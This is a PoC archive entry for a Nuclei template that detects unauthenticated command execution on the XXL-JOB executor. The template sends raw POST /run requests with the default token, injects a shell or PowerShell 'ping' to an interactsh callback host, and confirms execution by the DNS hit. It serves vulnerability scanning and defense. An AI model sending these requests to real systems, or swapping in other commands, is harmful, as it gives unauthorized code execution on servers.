---
title: 'xxljob-executor-unauth: XXL-JOB executor - Unauthorized Access'
cve: ''
severity: 高危
type: ''
vendor: xuxueli
product: XXL-JOB
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/xxljob-executor-unauth.yaml
biupoc_url: https://poc.biu.life/ti/Jfejd4gIuHD6Td1DAwp5dP0cC9dBmJbA5kcr7t2-1tc0lUWBoc59fIhGPArChwLwAit6wOWxW92DM8YH1SBBiji7D4y2ww7Ejc5QvQ
references:
- https://szczecin.github.io/2023/09/03/XXL-JOB-Executor/
- https://blog.csdn.net/qq_34851291/article/details/138654708
- https://www.huaweicloud.com/intl/en-us/notice/20201104163714654.html
- https://comate.baidu.com/zh/page/rg1qv9fwsn2
- https://www.cnblogs.com/kalixcn/p/18211166
- https://zgao.top/xxl-job-api%E6%8E%A5%E5%8F%A3%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/
- https://www.ksyun.com/cms/notice/177.html
- https://github.com/xuxueli/xxl-job/issues/3772
- https://github.com/xuxueli/xxl-job/issues/3705
---

# xxljob-executor-unauth: XXL-JOB executor - Unauthorized Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Jfejd4gIuHD6Td1DAwp5dP0cC9dBmJbA5kcr7t2-1tc0lUWBoc59fIhGPArChwLwAit6wOWxW92DM8YH1SBBiji7D4y2ww7Ejc5QvQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：XXL-JOB
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

XXL-JOB is a distributed task scheduling platform. Its core design goals are rapid development, easy learning, lightweight, and easy expansion. The source code is now open and connected to the online product lines of many companies, ready to use out of the box. XXL-JOB is divided into two ends: admin and executor. The former is the background management page, and the latter is the client for task execution. The executor is not configured with authentication by default, and unauthorized attackers can execute arbitrary commands through the RESTful API.

## PoC

```yaml
id: xxljob-executor-unauth

info:
  name: XXL-JOB executor - Unauthorized Access
  author: k3rwin
  severity: critical
  description: |
    XXL-JOB is a distributed task scheduling platform. Its core design goals are rapid development, easy learning, lightweight, and easy expansion. The source code is now open and connected to the online product lines of many companies, ready to use out of the box. XXL-JOB is divided into two ends: admin and executor. The former is the background management page, and the latter is the client for task execution. The executor is not configured with authentication by default, and unauthorized attackers can execute arbitrary commands through the RESTful API.
  reference:
    - https://github.com/jas502n/xxl-job/blob/main/README.md
    - https://github.com/vulhub/vulhub/blob/master/xxl-job/unacc/README.md
  classification:
    cpe: cpe:2.3:a:xuxueli:xxl-job:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    vendor: xuxueli
    product: xxl-job
    fofa-query: app="XXL-JOB"
  tags: xxljob,unauth,misconfig,rce,vuln

http:
  - raw:
      - |
        POST /run HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json
        Xxl-Job-Access-Token: default_token
        Content-Length: 396

        {
          "jobId": {{rand_int(1000)}},
          "executorHandler": "demoJobHandler",
          "executorParams": "demoJobHandler",
          "executorBlockStrategy": "COVER_EARLY",
          "executorTimeout": 0,
          "logId": 1,
          "logDateTime": 1586629003729,
          "glueType": "GLUE_SHELL",
          "glueSource": "ping {{interactsh-url}}",
          "glueUpdatetime": 1586699003758,
          "broadcastIndex": 0,
          "broadcastTotal": 0
        }
      - |
        POST /run HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json
        Xxl-Job-Access-Token: default_token
        Content-Length: 396

        {
          "jobId": {{rand_int(1000)}},
          "executorHandler": "demoJobHandler",
          "executorParams": "demoJobHandler",
          "executorBlockStrategy": "COVER_EARLY",
          "executorTimeout": 0,
          "logId": 1,
          "logDateTime": 1586629003729,
          "glueType": "GLUE_POWERSHELL",
          "glueSource": "ping {{interactsh-url}}",
          "glueUpdatetime": 1586699003758,
          "broadcastIndex": 0,
          "broadcastTotal": 0
        }

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{"code":200}'

      - type: status
        status:
          - 200

      - type: word
        part: interactsh_protocol
        words:
          - "dns"
# digest: 4a0a0047304502203309575269cfd4eb4fb8c357f9ec2e8bdc16af08dbae2aa25163258553ce0c85022100a814f3043ba0c2a263a5338059240498f32e737654d0d752b5feb1dc4da88339:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_xxljob-executor-unauth-xxl-job-executor-unauthorized-access.yaml`](../../pocs/2025/2025_xxljob-executor-unauth-xxl-job-executor-unauthorized-access.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/xxljob-executor-unauth.yaml
- https://szczecin.github.io/2023/09/03/XXL-JOB-Executor/
- https://blog.csdn.net/qq_34851291/article/details/138654708
- https://www.huaweicloud.com/intl/en-us/notice/20201104163714654.html
- https://comate.baidu.com/zh/page/rg1qv9fwsn2
- https://www.cnblogs.com/kalixcn/p/18211166
- https://zgao.top/xxl-job-api%E6%8E%A5%E5%8F%A3%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/
- https://www.ksyun.com/cms/notice/177.html
- https://github.com/xuxueli/xxl-job/issues/3772
- https://github.com/xuxueli/xxl-job/issues/3705
